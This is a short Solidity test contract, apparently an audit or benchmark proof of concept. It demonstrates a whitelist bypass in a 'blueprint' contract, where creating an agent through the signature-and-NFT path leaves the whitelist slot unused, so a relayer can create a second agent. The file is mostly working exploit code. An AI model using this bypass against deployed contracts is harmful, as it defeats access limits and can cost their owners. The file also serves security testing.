// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address signer = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);

        // Normal setup: owner whitelists the signer and configures NFTs.
        blueprint.addWhitelistAddress(signer);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        string memory proposal = "proposal";
        string memory serverURL = "server";
        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");

        // First agent creation through the signature path.
        (bytes memory sig1,) = generateSignature(p1, proposal, serverURL);
        vm.prank(relayer);
        blueprint.createAgentWithSigWithNFT(p1, proposal, address(0), serverURL, sig1, 1);

        // The signature path must not have consumed the whitelist slot.
        assertEq(uint256(blueprint.whitelistUsers(signer)), 1, "whitelist status changed");

        // Second agent creation with a fresh projectId, tokenId and signature.
        (bytes memory sig2,) = generateSignature(p2, proposal, serverURL);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            p2, proposal, address(0), serverURL, sig2, 2
        );

        vm.prank(relayer);
        bool ok = _bypass("whitelistedSecondAgentViaSig", address(blueprint), data);
        assertTrue(ok, "second agent via sig did not succeed");
    }
}
